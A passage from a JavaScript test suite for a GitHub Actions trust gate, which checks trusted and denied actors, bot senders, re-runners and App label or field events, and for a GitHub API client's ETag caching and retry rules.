  const { outputs } = await appLabel({ event: { action: "labeled", label: { name: "agent-ready" }, issue: {}, sender: LANES_APP } });
  assert.deepEqual(outputs, STOPPED("untrusted-actor"));
});

test("app-label:the App applying any other label stops with bot-actor and reads nothing", async () => {
  const { outputs, calls } = await appLabel({ label: "needs-human" });
  assert.deepEqual(outputs, STOPPED("bot-actor"));
  assert.deepEqual(calls, []);
});

test("app-label:an App issues event other than labeled stops with bot-actor", async () => {
  const { outputs, calls } = await appLabel({ action: "unlabeled" });
  assert.deepEqual(outputs, STOPPED("bot-actor"));
  assert.deepEqual(calls, []);
});

test("app-label: the App's field_added stops with bot-actor and reads nothing", async () => {
  const { outputs, calls } = await appLabel({ action: "field_added", event: { action: "field_added", issue: { number: 7 }, sender: LANES_APP } });
  assert.deepEqual(outputs, STOPPED("bot-actor"));
  assert.deepEqual(calls, []);
});

test("app-label: a listed human's field_added proceeds on the sender", async () => {
  const { outputs } = await appLabel({ event: { action: "field_added", issue: { number: 7 }, sender: KYLE, repository: { full_name: REPOSITORY } }, triggeringActor: "kyle-sexton" });
  assert.deepEqual(outputs, ACTORS_OK);
});

test("app-label: an unlisted sender's field_added stops with untrusted-actor", async () => {
  const { outputs } = await appLabel({ event: { action: "field_added", issue: { number: 7 }, sender: STRANGER, repository: { full_name: REPOSITORY } }, triggeringActor: "stranger" });
  assert.deepEqual(outputs, STOPPED("untrusted-actor"));
});

test("app-label:unset, the App's agent-ready label still stops with bot-actor", async () => {
  const { outputs, calls } = await appLabel({ appLabel: "" });
  assert.deepEqual(outputs, STOPPED("bot-actor"));
  assert.deepEqual(calls, []);
});

test("app-label:an unlisted re-runner of the App's run stops with untrusted-rerunner", async () => {
  const { outputs } = await appLabel({ triggeringActor: "stranger" });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
});

test("app-label:a listed bot re-runner of the App's run stops with untrusted-rerunner", async () => {
  const { outputs } = await appLabel({ triggeringActor: "claude[bot]" });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
});

test("app-label:another listed bot applying agent-ready still stops with untrusted-actor", async () => {
  const { outputs, calls } = await appLabel({ sender: LISTED_BOT, triggeringActor: "claude[bot]" });
  assert.deepEqual(outputs, STOPPED("untrusted-actor"));
  assert.deepEqual(calls, []);
});

test("app-label:a human's agent-ready label proceeds as before", async () => {
  const { outputs, calls } = await appLabel({ sender: KYLE, triggeringActor: "kyle-sexton" });
  assert.deepEqual(outputs, ACTORS_OK);
  assert.deepEqual(calls, [OWN_ROUTE]);
});

test("app-label:outside issues, the App sender still stops with bot-actor", async () => {
  const { outputs, calls } = await appLabel({ eventName: "workflow_dispatch" });
  assert.deepEqual(outputs, STOPPED("bot-actor"));
  assert.deepEqual(calls, []);
});

function appField({ fieldId = 48484079, optionId = 84879220, sender = LANES_APP, issue = { number: 7 }, ...rest } = {}) {
  const github = fakeGitHub({});
  return gate({
    eventName: "issues",
    event: {
      action: "field_added",
      issue,
      issue_field: { id: fieldId },
      issue_field_value: { option: { id: optionId } },
      sender,
      repository: { full_name: REPOSITORY },
    },
    github,
    requirePr: "false",
    requireKind: "human",
    deniedActorIds: "337595936",
    lanesAppId: "337595936",
    appFieldId: "48484079",
    appFieldOption: "84879220",
    triggeringActor: "melodic-automation-lanes[bot]",
    ...rest,
  }).then((outputs) => ({ outputs, calls: github.calls }));
}

test("app-field: the App setting the field to the option proceeds and reads only its own run", async () => {
  const { outputs, calls } = await appField();
  assert.deepEqual(outputs, ACTORS_OK);
  assert.deepEqual(calls, [OWN_ROUTE]);
});

test("app-field: the App setting another field or another option stops with bot-actor and reads nothing", async () => {
  for (const [name, args] of [
    ["another field", { fieldId: 1 }],
    ["another option", { optionId: 86380002 }],
    ["no option", { optionId: null }],
  ]) {
    const { outputs, calls } = await appField(args);
    assert.deepEqual(outputs, STOPPED("bot-actor"), name);
    assert.deepEqual(calls, [], name);
  }
});

test("app-field: one input of the pair alone keeps the App's field event stopped with bot-actor", async () => {
  for (const [name, args] of [
    ["no option input", { appFieldOption: "" }],
    ["no field input", { appFieldId: "" }],
    ["a malformed option input", { appFieldOption: "84879220 1" }],
  ]) {
    const { outputs, calls } = await appField(args);
    assert.deepEqual(outputs, STOPPED("bot-actor"), name);
    assert.deepEqual(calls, [], name);
  }
});

test("app-field: a listed human re-running the App's field run proceeds; an unlisted one stops", async () => {
  assert.deepEqual((await appField({ triggeringActor: "kyle-sexton" })).outputs, ACTORS_OK);
  assert.deepEqual((await appField({ triggeringActor: "stranger" })).outputs, STOPPED("untrusted-rerunner"));
});

test("app-field: an App field event with no issue number stops with untrusted-actor", async () => {
  const { outputs } = await appField({ issue: {} });
  assert.deepEqual(outputs, STOPPED("untrusted-actor"));
});

test("app-field: the App's agent-ready label stops with bot-actor when only the field pair is set", async () => {
  const { outputs, calls } = await appLabel({ appLabel: undefined, appFieldId: "48484079", appFieldOption: "84879220" });
  assert.deepEqual(outputs, STOPPED("bot-actor"));
  assert.deepEqual(calls, []);
});

test("app-field: a listed human's field write proceeds on the sender; a stranger's stops", async () => {
  assert.deepEqual((await appField({ sender: KYLE, triggeringActor: "kyle-sexton" })).outputs, ACTORS_OK);
  assert.deepEqual((await appField({ sender: STRANGER, triggeringActor: "stranger" })).outputs, STOPPED("untrusted-actor"));
});

test("app-field-name: resolves Work status and option ids from trusted pr-pipeline.yaml without org API calls", async () => {
  const configPath = path.resolve(HERE, "../../../docs/conventions/pr-pipeline.yaml");
  const github = fakeGitHub({});
  const outputs = await gate({
    eventName: "issues",
    event: {
      action: "field_added",
      issue: { number: 7 },
      issue_field: { id: 48484079, name: "Work status" },
      issue_field_value: { option: { id: 84879220, name: "agent-ready" } },
      sender: LANES_APP,
      repository: { full_name: REPOSITORY },
    },
    github,
    requirePr: "false",
    requireKind: "human",
    deniedActorIds: "337595936",
    lanesAppId: "337595936",
    appFieldName: "Work status",
    appFieldOptionName: "agent-ready",
    appFieldConfig: configPath,
    triggeringActor: "melodic-automation-lanes[bot]",
  });
  assert.deepEqual(outputs, ACTORS_OK);
  assert.deepEqual(github.calls, [OWN_ROUTE]);

  const wrongOption = await gate({
    eventName: "issues",
    event: {
      action: "field_added",
      issue: { number: 7 },
      issue_field: { id: 48484079, name: "Work status" },
      issue_field_value: { option: { id: 86380002, name: "confirmed" } },
      sender: LANES_APP,
      repository: { full_name: REPOSITORY },
    },
    github: fakeGitHub({}),
    requirePr: "false",
    requireKind: "human",
    deniedActorIds: "337595936",
    lanesAppId: "337595936",
    appFieldName: "Work status",
    appFieldOptionName: "agent-ready",
    appFieldConfig: configPath,
    triggeringActor: "melodic-automation-lanes[bot]",
  });
  assert.deepEqual(wrongOption, STOPPED("bot-actor"));

  const missingConfig = await gate({
    eventName: "issues",
    event: {
      action: "field_added",
      issue: { number: 7 },
      issue_field: { id: 48484079, name: "Work status" },
      issue_field_value: { option: { id: 84879220, name: "agent-ready" } },
      sender: LANES_APP,
      repository: { full_name: REPOSITORY },
    },
    github: fakeGitHub({}),
    requirePr: "false",
    requireKind: "human",
    deniedActorIds: "337595936",
    lanesAppId: "337595936",
    appFieldName: "Work status",
    appFieldOptionName: "agent-ready",
    appFieldConfig: path.join(dir, "missing.yaml"),
    triggeringActor: "melodic-automation-lanes[bot]",
  });
  assert.deepEqual(missingConfig, STOPPED("list-unreadable"));

  const laneConfigPath = path.resolve(HERE, "../../automation-lanes.json");
  const jsonGithub = fakeGitHub({});
  const jsonOutputs = await gate({
    eventName: "issues",
    event: {
      action: "field_added",
      issue: { number: 7 },
      issue_field: { id: 48484079, name: "Work status" },
      issue_field_value: { option: { id: 84879220, name: "agent-ready" } },
      sender: LANES_APP,
      repository: { full_name: REPOSITORY },
    },
    github: jsonGithub,
    requirePr: "false",
    requireKind: "human",
    deniedActorIds: "337595936",
    lanesAppId: "337595936",
    appFieldName: "Work status",
    appFieldOptionName: "agent-ready",
    appFieldConfig: laneConfigPath,
    triggeringActor: "melodic-automation-lanes[bot]",
  });
  assert.deepEqual(jsonOutputs, ACTORS_OK);
  assert.deepEqual(jsonGithub.calls, [OWN_ROUTE]);
});

test("app-label: accepts comma-separated command labels for dossier chaining and refuses unlisted labels", async () => {
  const ok = await appLabel({
    appLabel: "needs-exploration,needs-research,needs-prototype",
    label: "needs-research",
  });
  assert.deepEqual(ok.outputs, ACTORS_OK);
  const bad = await appLabel({
    appLabel: "needs-exploration,needs-research,needs-prototype",
    label: "agent-ready",
  });
  assert.deepEqual(bad.outputs, STOPPED("bot-actor"));
});

test("require-pr: a value other than true or false stops with no-pr, even for a valid PR", async () => {
  const github = fakeGitHub({ [pullRoute]: fixture("api-pull-42.json") });
  assert.deepEqual(
    await gate({
      eventName: "workflow_dispatch",
      event: fixture("event-workflow-dispatch.json"),
      github,
      prNumber: "42",
      requirePr: "no",
    }),
    STOPPED("no-pr"),
  );
});

test("require-pr: true keeps today's PR rules", async () => {
  const github = fakeGitHub({ [pullRoute]: fixture("api-pull-42.json") });
  assert.deepEqual(
    await gate({
      eventName: "workflow_dispatch",
      event: fixture("event-workflow-dispatch.json"),
      github,
      prNumber: "42",
      requirePr: "true",
    }),
    PROCEED,
  );
});

test("an event the gate does not handle stops with no-pr", async () => {
  assert.deepEqual(
    await gate({ eventName: "pull_request_target", event: fixture("event-pull-request.json") }),
    STOPPED("no-pr"),
  );
});

test("a missing list stops with list-unreadable", async () => {
  assert.deepEqual(
    await gate({
      eventName: "pull_request",
      event: fixture("event-pull-request.json"),
      list: path.join(dir, "absent.json"),
    }),
    STOPPED("list-unreadable"),
  );
});

test("a list that is not JSON stops with list-unreadable", async () => {
  assert.deepEqual(
    await gate({
      eventName: "pull_request",
      event: fixture("event-pull-request.json"),
      list: writeJson("list.json", "{ not json"),
    }),
    STOPPED("list-unreadable"),
  );
});

const validActor = { id: 153232337, login: "kyle-sexton", kind: "human" };
for (const [label, list] of [
  ["a string id", { version: 1, actors: [{ ...validActor, id: "153232337" }] }],
  ["an id of zero", { version: 1, actors: [{ ...validActor, id: 0 }] }],
  ["a fractional id", { version: 1, actors: [{ ...validActor, id: 1.5 }] }],
  ["an unknown kind", { version: 1, actors: [{ ...validActor, kind: "admin" }] }],
  ["a missing login", { version: 1, actors: [{ id: 153232337, kind: "human" }] }],
  ["an extra actor key", { version: 1, actors: [{ ...validActor, trusted: true }] }],
  ["an extra top-level key", { version: 1, actors: [validActor], extra: [] }],
  ["version 2", { version: 2, actors: [validActor] }],
  ["actors not an array", { version: 1, actors: { 0: validActor } }],
  ["a null actor", { version: 1, actors: [null] }],
]) {
  test(`a schema-invalid list (${label}) stops with list-unreadable`, async () => {
    assert.deepEqual(
      await gate({
        eventName: "pull_request",
        event: fixture("event-pull-request.json"),
        list: writeJson("list.json", list),
      }),
      STOPPED("list-unreadable"),
    );
  });
}

test("loadTrustedActors returns the listed ids", () => {
  assert.deepEqual(
    [...loadTrustedActors(LIST)].sort((a, b) => a - b),
    [49699333, 153232337, 209825114, 337595936],
  );
});

const LANES_BOT = { login: "melodic-automation-lanes[bot]", id: 337595936, type: "Bot" };
const DENY_BOT = "337595936";

test("bot-actor: a listed lanes bot proceeds when no id is denied", async () => {
  const event = fixture("event-pull-request.json");
  event.sender = LANES_BOT;
  assert.deepEqual(await gate({ eventName: "pull_request", event }), PROCEED);
});

test("bot-actor: a denied sender stops even though it is listed", async () => {
  const event = fixture("event-pull-request.json");
  event.sender = LANES_BOT;
  assert.deepEqual(
    await gate({ eventName: "pull_request", event, deniedActorIds: DENY_BOT }),
    STOPPED("bot-actor"),
  );
});

test("bot-actor: a denied dispatcher on workflow_dispatch stops", async () => {
  const event = fixture("event-workflow-dispatch.json");
  event.sender = LANES_BOT;
  const github = fakeGitHub({
    [`GET /repos/${REPOSITORY}/pulls/42`]: fixture("api-pull-42.json"),
  });
  assert.deepEqual(
    await gate({
      eventName: "workflow_dispatch",
      event,
      github,
      prNumber: "42",
      deniedActorIds: DENY_BOT,
    }),
    STOPPED("bot-actor"),
  );
});

for (const field of ["actor", "triggering_actor"]) {
  test(`bot-actor: a denied workflow_run.${field} stops`, async () => {
    const event = fixture("event-workflow-run.json");
    event.workflow_run[field] = LANES_BOT;
    const github = fakeGitHub({ [commitPulls]: [fixture("api-pull-42.json")] });
    assert.deepEqual(
      await gate({ eventName: "workflow_run", event, github, deniedActorIds: DENY_BOT }),
      STOPPED("bot-actor"),
    );
  });
}

test("untrusted-rerunner: a denied re-runner, matched by its listed login, stops with no skip mapping", async () => {
  assert.deepEqual(
    await gate({
      eventName: "pull_request",
      event: fixture("event-pull-request.json"),
      deniedActorIds: `1, ${DENY_BOT}`,
      triggeringActor: "Melodic-Automation-Lanes[bot]",
    }),
    STOPPED("untrusted-rerunner"),
  );
});

test("bot-actor: a denied id that is not among the actors does not stop", async () => {
  assert.deepEqual(
    await gate({
      eventName: "pull_request",
      event: fixture("event-pull-request.json"),
      deniedActorIds: DENY_BOT,
    }),
    PROCEED,
  );
});

test("bot-actor: a malformed denied-id list stops with list-unreadable", async () => {
  assert.deepEqual(
    await gate({
      eventName: "pull_request",
      event: fixture("event-pull-request.json"),
      deniedActorIds: "337595936,lanes-bot",
    }),
    STOPPED("list-unreadable"),
  );
});

test("untrusted-rerunner: an unlisted re-runner of a trusted run stops", async () => {
  assert.deepEqual(
    await gate({
      eventName: "pull_request",
      event: fixture("event-pull-request.json"),
      triggeringActor: "stranger",
    }),
    STOPPED("untrusted-rerunner"),
  );
});

test("untrusted-rerunner: an empty re-runner login does not skip the check of the record's id", async () => {
  for (const [rerunner, expected] of [
    [USERS["kyle-sexton"], PROCEED],
    [STRANGER, STOPPED("untrusted-rerunner")],
  ]) {
    assert.deepEqual(
      await gate({
        eventName: "pull_request",
        event: fixture("event-pull-request.json"),
        triggeringActor: "",
        rerunner,
      }),
      expected,
    );
  }
});

test("an unreadable event payload stops the gate instead of throwing", async () => {
  const outputPath = writeJson("output", "");
  await main({
    env: {
      EVENT_NAME: "pull_request",
      EVENT_PATH: path.join(dir, "absent-event.json"),
      TRUSTED_ACTORS_PATH: LIST,
      REPOSITORY,
      GITHUB_OUTPUT: outputPath,
    },
    github: fakeGitHub({}),
  });
  assert.equal(readOutputs(readFileSync(outputPath, "utf8")).proceed, "false");
});

test("a missing repository stops the gate even when the head repo is null", async () => {
  const event = fixture("event-pull-request.json");
  event.pull_request.head.repo = null;
  const outputPath = writeJson("output", "");
  await main({
    env: {
      EVENT_NAME: "pull_request",
      EVENT_PATH: writeJson("event.json", event),
      TRUSTED_ACTORS_PATH: LIST,
      GITHUB_OUTPUT: outputPath,
    },
    github: fakeGitHub({}),
  });
  assert.deepEqual(readOutputs(readFileSync(outputPath, "utf8")), STOPPED("no-pr"));
});

test("the CLI exits 0 with proceed=false when its inputs are missing", () => {
  const outputPath = writeJson("output", "");
  const result = spawnSync(process.execPath, [SCRIPT], {
    env: { PATH: process.env.PATH, GITHUB_OUTPUT: outputPath },
    encoding: "utf8",
  });
  assert.equal(result.status, 0);
  assert.equal(readOutputs(readFileSync(outputPath, "utf8")).proceed, "false");
});

test("createGitHub sends the token and raises GitHubError with the status on failure", async () => {
  const seen = [];
  const fetchImpl = async (url, init) => {
    seen.push({ url, auth: init.headers.Authorization, method: init.method });
    return url.endsWith("/ok")
      ? new Response(JSON.stringify({ ok: 1 }), { status: 200 })
      : new Response("{}", { status: 404 });
  };
  const github = createGitHub({ token: "t0ken", apiUrl: "https://api.example", fetchImpl });
  assert.deepEqual(await github("GET", "/ok"), { ok: 1 });
  await assert.rejects(github("GET", "/missing"), (error) => {
    assert.ok(error instanceof GitHubError);
    assert.equal(error.status, 404);
    return true;
  });
  assert.deepEqual(seen[0], { url: "https://api.example/ok", auth: "Bearer t0ken", method: "GET" });
});

test("createGitHub returns null for a success with no body", async () => {
  const fetchImpl = async () => new Response(null, { status: 201 });
  const github = createGitHub({ token: "t", apiUrl: "https://api.example", fetchImpl });
  assert.equal(await github("POST", "/repos/o/r/actions/runs/1/rerun"), null);
});

test("createGitHub raises on a GraphQL response that carries errors", async () => {
  const fetchImpl = async () =>
    new Response(JSON.stringify({ data: null, errors: [{ message: "nope" }] }), { status: 200 });
  const github = createGitHub({ token: "t", apiUrl: "https://api.example", fetchImpl });
  await assert.rejects(github("POST", "/graphql", { query: "{}" }), GitHubError);
});

test("createGitHub opted into keepGraphQLErrors returns the answer with its errors", async () => {
  const answer = { data: { repository: { p0: null } }, errors: [{ type: "NOT_FOUND", path: ["repository", "p0"] }] };
  const fetchImpl = async () => new Response(JSON.stringify(answer), { status: 200 });
  const github = createGitHub({ token: "t", apiUrl: "https://api.example", fetchImpl, keepGraphQLErrors: true });
  assert.deepEqual(await github("POST", "/graphql", { query: "{}" }), answer);
});

function conditional(answers) {
  const sent = [];
  const fetchImpl = async (url, init) => {
    const ifNoneMatch = init.headers["If-None-Match"];
    sent.push(`${init.method} ${url.slice("https://api.example".length)} ${init.headers.Authorization} ${ifNoneMatch ?? "-"}`);
    const { etag = null, body = "{}", status = 200, headers = {} } = answers.shift();
    const all = { ...headers, ...(etag === null ? {} : { etag }) };
    return status === 304 || (etag !== null && ifNoneMatch === etag)
      ? new Response(null, { status: 304, headers: all })
      : new Response(body, { status, headers: { "content-type": "application/json", ...all } });
  };
  const latch = { guard: (f) => f, waitOut: async () => {}, waits: () => false };
  const options = { token: "t", apiUrl: "https://api.example", fetchImpl, latch, sleep: async () => {}, random: () => 0, log: () => {} };
  return { sent, options };
}
const RUN_PATH = "/repos/o/r/actions/runs/7";

test("createGitHub sends a repeated GET with the kept ETag, and a 304 returns the kept body with the 304's rate-limit headers", async () => {
  const gh = conditional([
    { etag: '"e1"', body: '{"id":7}', headers: { "x-ratelimit-remaining": "10" } },
    { etag: '"e1"', headers: { "x-ratelimit-remaining": "9" } },
  ]);
  const seen = [];
  const github = createGitHub({ ...gh.options, onResponse: (response) => seen.push(response.headers.get("x-ratelimit-remaining")) });
  assert.deepEqual(await github("GET", RUN_PATH), { id: 7 });
  assert.deepEqual(await github("GET", RUN_PATH), { id: 7 });
  assert.deepEqual(gh.sent, [`GET ${RUN_PATH} Bearer t -`, `GET ${RUN_PATH} Bearer t "e1"`]);
  assert.deepEqual(seen, ["10", "9"]);
});

test("createGitHub returns a changed answer to a conditional GET and keeps it for the next one", async () => {
  const gh = conditional([{ etag: '"e1"', body: '{"id":1}' }, { etag: '"e2"', body: '{"id":2}' }, { etag: '"e2"' }]);
  const github = createGitHub(gh.options);
  assert.deepEqual(await github("GET", RUN_PATH), { id: 1 });
  assert.deepEqual(await github("GET", RUN_PATH), { id: 2 });
  assert.deepEqual(await github("GET", RUN_PATH), { id: 2 });
  assert.deepEqual(gh.sent.map((line) => line.split(" ").at(-1)), ["-", '"e1"', '"e2"']);
});

test("createGitHub fails closed: a 304 with no kept answer throws, as does any error to a conditional GET", async () => {
  const noEtag = conditional([{ body: '{"id":7}' }, { status: 304 }]);
  const github = createGitHub(noEtag.options);
  await github("GET", RUN_PATH);
  await assert.rejects(github("GET", RUN_PATH), (error) => error instanceof GitHubError && error.status === 304);
  assert.equal(noEtag.sent[1].split(" ").at(-1), "-");
  for (const status of [404, 403, 500]) {
    const gh = conditional([{ etag: '"e1"', body: '{"id":7}' }, { status }, { status }, { status }]);
    const client = createGitHub(gh.options);
    await client("GET", RUN_PATH);
    await assert.rejects(client("GET", RUN_PATH), (error) => error instanceof GitHubError && error.status === status, String(status));
  }
});

test("createGitHub keeps no body it could not parse, so the next read is unconditional", async () => {
  const broken = { etag: '"e1"', body: '{"id":' };
  const gh = conditional([broken, broken, broken, { etag: '"e1"', body: '{"id":7}' }]);
  const github = createGitHub(gh.options);
  await assert.rejects(github("GET", RUN_PATH), SyntaxError);
  assert.deepEqual(await github("GET", RUN_PATH), { id: 7 });
  assert.equal(gh.sent[3].split(" ").at(-1), "-");
});

test("createGitHub passes a GET with its own If-None-Match through, and never sends a POST conditionally", async () => {
  const gh = conditional([{ etag: '"e1"', body: "[]" }, { status: 304 }, { body: '{"data":{}}' }, { body: '{"data":{}}' }]);
  const github = createGitHub(gh.options);
  await github("GET", RUN_PATH);
  await assert.rejects(github("GET", RUN_PATH, undefined, { "If-None-Match": '"x"' }), (error) => error.status === 304);
  await github("POST", "/graphql", { query: "{}" });
  await github("POST", "/graphql", { query: "{}" });
  assert.deepEqual(gh.sent.slice(1).map((line) => line.split(" ").at(-1)), ['"x"', "-", "-"]);
});

test("a GITHUB_READ_STORE directory carries kept answers to a later client on the same token only", async () => {
  const dir = path.join(tempDir("read-store-"), "reads");
  const first = conditional([{ etag: '"e1"', body: '{"id":7}' }]);
  await createGitHub({ ...first.options, store: readStore(dir) })("GET", RUN_PATH);
  const later = conditional([{ etag: '"e1"' }]);
  assert.deepEqual(await createGitHub({ ...later.options, store: readStore(dir) })("GET", RUN_PATH), { id: 7 });
  assert.deepEqual(later.sent, [`GET ${RUN_PATH} Bearer t "e1"`]);
  const other = conditional([{ etag: '"e1"', body: '{"id":8}' }]);
  assert.deepEqual(await createGitHub({ ...other.options, token: "u", store: readStore(dir) })("GET", RUN_PATH), { id: 8 });
  assert.deepEqual(other.sent, [`GET ${RUN_PATH} Bearer u -`]);
});

test("createGitHub keeps a JSON read and a diff read of one URL apart, and returns the diff as text", async () => {
  const gh = conditional([{ etag: '"e1"', body: '{"id":7}' }, { etag: '"e2"', body: "diff --git a/x b/x\n", headers: { "content-type": "application/vnd.github.diff; charset=utf-8" } }, { status: 304 }, { status: 304 }]);
  const github = createGitHub(gh.options);
  assert.deepEqual(await github("GET", RUN_PATH), { id: 7 });
  assert.equal(await github("GET", RUN_PATH, undefined, { Accept: "application/vnd.github.diff" }), "diff --git a/x b/x\n");
  assert.equal(gh.sent[1].split(" ").at(-1), "-", "the diff read is not sent with the JSON read's ETag");
  assert.deepEqual(await github("GET", RUN_PATH), { id: 7 });
  assert.equal(await github("GET", RUN_PATH, undefined, { Accept: "application/vnd.github.diff" }), "diff --git a/x b/x\n");
  assert.deepEqual(gh.sent.slice(2).map((line) => line.split(" ").at(-1)), ['"e1"', '"e2"']);
});

test("a GITHUB_READ_STORE file that cannot be read, or names another URL, counts as absent", async () => {
  for (const spoil of [() => "{not json", (text) => text.replace("/runs/7", "/runs/8")]) {
    const dir = tempDir("read-store-");
    const first = conditional([{ etag: '"e1"', body: '{"id":7}' }]);
    await createGitHub({ ...first.options, store: readStore(dir) })("GET", RUN_PATH);
    const [file] = readdirSync(dir).map((name) => path.join(dir, name));
    writeFileSync(file, spoil(readFileSync(file, "utf8")));
    const later = conditional([{ etag: '"e1"', body: '{"id":7}' }]);
    await createGitHub({ ...later.options, store: readStore(dir) })("GET", RUN_PATH);
    assert.deepEqual(later.sent, [`GET ${RUN_PATH} Bearer t -`]);
  }
});

function flaky(answers) {
  const sent = [];
  const slept = [];
  const fetchImpl = async (url, init) => {
    sent.push(`${init.method} ${url.slice("https://api.example".length)}`);
    const answer = answers.shift();
    if (answer instanceof Error) {
      throw answer;
    }
    return new Response(answer.body ?? "{}", { status: answer.status, headers: answer.headers });
  };
  const options = { token: "t", apiUrl: "https://api.example", fetchImpl, sleep: async (ms) => slept.push(ms), log: () => {} };
  return { sent, slept, options };
}
const PULLS_PATH = "/repos/o/r/commits/b71c10a14e3a918023100604e2272592ed11f677/pulls?per_page=100&page=1";

test("createGitHub sends a GET that answered 500 again and returns the next answer", async () => {
  const gh = flaky([{ status: 500 }, { status: 200, body: '[{"number":7}]' }]);
  const github = createGitHub({ ...gh.options, random: () => 0.5 });
  assert.deepEqual(await github("GET", PULLS_PATH), [{ number: 7 }]);
  assert.deepEqual(gh.sent, [`GET ${PULLS_PATH}`, `GET ${PULLS_PATH}`]);
  assert.deepEqual(gh.slept, [1000]);
});

test("createGitHub's resend waits are full jitter: none when random is 0, the whole cap when it is 1", async () => {
  for (const [random, waits] of [[0, [0, 0]], [1, [2000, 4000]]]) {
    const gh = flaky([{ status: 500 }, { status: 502 }, { status: 200, body: "[]" }]);
    const github = createGitHub({ ...gh.options, random: () => random });
    assert.deepEqual(await github("GET", PULLS_PATH), []);
    assert.deepEqual(gh.slept, waits, String(random));
  }
});

test("createGitHub sends a GET answered 200 with an empty body again", async () => {
  const gh = flaky([{ status: 200, body: "" }, { status: 200, body: '[{"number":7}]' }]);
  const github = createGitHub({ ...gh.options, random: () => 0.5 });
  assert.deepEqual(await github("GET", PULLS_PATH), [{ number: 7 }]);
  assert.deepEqual(gh.slept, [1000]);
});

test("createGitHub sends a GET answered 200 with cut-off JSON again", async () => {
  const json = { "content-type": "application/json; charset=utf-8" };
  const gh = flaky([{ status: 200, body: '[{"num', headers: json }, { status: 200, body: "[]", headers: json }]);
  const github = createGitHub({ ...gh.options, random: () => 0 });
  assert.deepEqual(await github("GET", PULLS_PATH), []);
  assert.equal(gh.sent.length, 2);
});

test("createGitHub sends a GET whose fetch threw again", async () => {
  const gh = flaky([new TypeError("fetch failed"), { status: 200, body: "[]" }]);
  const github = createGitHub({ ...gh.options, random: () => 1 });
  assert.deepEqual(await github("GET", PULLS_PATH), []);
  assert.deepEqual(gh.slept, [2000]);
});

test("createGitHub gives up on a GET after three 5xx answers and raises the last status", async () => {
  const gh = flaky([{ status: 500 }, { status: 502 }, { status: 503 }, { status: 200 }]);
  const github = createGitHub({ ...gh.options, random: () => 0.5 });
  await assert.rejects(github("GET", PULLS_PATH), (error) => error instanceof GitHubError && error.status === 503);
  assert.equal(gh.sent.length, 3);
  assert.deepEqual(gh.slept, [1000, 2000]);
});

test("createGitHub sends a 404, a 403 and a POST answered 500 once", async () => {
  const gh = flaky([{ status: 404 }, { status: 403 }, { status: 500 }]);
  const github = createGitHub({ ...gh.options, random: () => 0 });
  await assert.rejects(github("GET", "/missing"), (error) => error.status === 404);
  await assert.rejects(github("GET", "/refused"), (error) => error.status === 403);
  await assert.rejects(github("POST", "/repos/o/r/dispatches", {}), (error) => error.status === 500);
  assert.equal(gh.sent.length, 3);
  assert.deepEqual(gh.slept, []);
});

const FIELDS_PATH = "/repos/o/r/issues/7/issue-field-values";
test("createGitHub sends a resendOnce write answered 500 again once and returns the next answer", async () => {
  const gh = flaky([{ status: 500 }, { status: 200, body: '[{"issue_field_id":1}]' }]);
  const github = createGitHub({ ...gh.options, random: () => 0 });
  assert.deepEqual(await github("POST", FIELDS_PATH, {}, {}, { resendOnce: true }), [{ issue_field_id: 1 }]);
  assert.deepEqual(gh.sent, [`POST ${FIELDS_PATH}`, `POST ${FIELDS_PATH}`]);
  assert.deepEqual(gh.slept, [3000]);
});

test("createGitHub sends a resendOnce write that lost its socket again once", async () => {
  const reset = Object.assign(new TypeError("fetch failed"), { cause: { code: "ECONNRESET" } });
  const gh = flaky([reset, { status: 200, body: "[]" }]);
  const github = createGitHub({ ...gh.options, random: () => 0 });
  assert.deepEqual(await github("POST", FIELDS_PATH, {}, {}, { resendOnce: true }), []);
  assert.equal(gh.sent.length, 2);
});

test("createGitHub raises a resendOnce write's second 5xx and sends no third", async () => {
  const gh = flaky([{ status: 500 }, { status: 502 }, { status: 200, body: "[]" }]);
  const github = createGitHub({ ...gh.options, random: () => 0 });
  await assert.rejects(github("POST", FIELDS_PATH, {}, {}, { resendOnce: true }), (error) => error instanceof GitHubError && error.status === 502);
  assert.equal(gh.sent.length, 2);
  assert.deepEqual(gh.slept, [3000]);
});

test("createGitHub never resends a resendOnce write answered 429 or 403", async () => {
  const limited = { "x-ratelimit-remaining": "0", "x-ratelimit-reset": "9999999999", "retry-after": "60" };
  for (const answer of [{ status: 429, headers: limited }, { status: 403, body: '{"message":"secondary rate limit"}' }]) {
    const gh = flaky([answer, { status: 200, body: "[]" }]);
    const github = createGitHub({ ...gh.options, random: () => 0, latch: { guard: (f) => f, waitOut: async () => {}, waits: () => false } });
    await assert.rejects(github("POST", FIELDS_PATH, {}, {}, { resendOnce: true }), (error) => error.status === answer.status);
    assert.equal(gh.sent.length, 1, String(answer.status));
  }
});

test("createGitHub sends a write not marked resendOnce once on a 500", async () => {
  const gh = flaky([{ status: 500 }, { status: 200, body: "[]" }]);
  const github = createGitHub({ ...gh.options, random: () => 0 });
  await assert.rejects(github("POST", FIELDS_PATH, {}), (error) => error.status === 500);
  assert.equal(gh.sent.length, 1);
  assert.deepEqual(gh.slept, []);
});

const ISSUE_QUERY = 'query($n: Int!) { repository(owner: "o", name: "r") { issue(number: $n) { title } } }';
const dropped = () => Object.assign(new TypeError("fetch failed"), { cause: { code: "ECONNRESET" } });

test("createGitHub sends a GraphQL query that answered 502 or lost its socket again", async () => {
  const gh = flaky([{ status: 502 }, dropped(), { status: 200, body: '{"data":{"ok":true}}' }]);
  const github = createGitHub({ ...gh.options, random: () => 0.5 });
  assert.deepEqual(await github("POST", "/graphql", { query: ISSUE_QUERY, variables: { n: 1 } }), { data: { ok: true } });
  assert.deepEqual(gh.sent, ["POST /graphql", "POST /graphql", "POST /graphql"]);
  assert.deepEqual(gh.slept, [1000, 2000]);
});

test("createGitHub sends a GraphQL query again when a comment or the shorthand starts it", async () => {
  const gh = flaky([dropped(), { status: 200, body: '{"data":{}}' }, dropped(), { status: 200, body: '{"data":{}}' }]);
  const github = createGitHub({ ...gh.options, random: () => 0 });
  await github("POST", "/graphql", { query: `# the closer\n${ISSUE_QUERY}` });
  await github("POST", "/graphql", { query: "{ viewer { login } }" });
  assert.equal(gh.sent.length, 4);
});

test("createGitHub sends a GraphQL mutation once, on a 500 and on a dropped socket", async () => {
  const mutation = "mutation($id: ID!) { resolveReviewThread(input: {threadId: $id}) { thread { id } } }";
  const mixed = `${ISSUE_QUERY}\nmutation M { addStar(input: {}) { clientMutationId } }`;
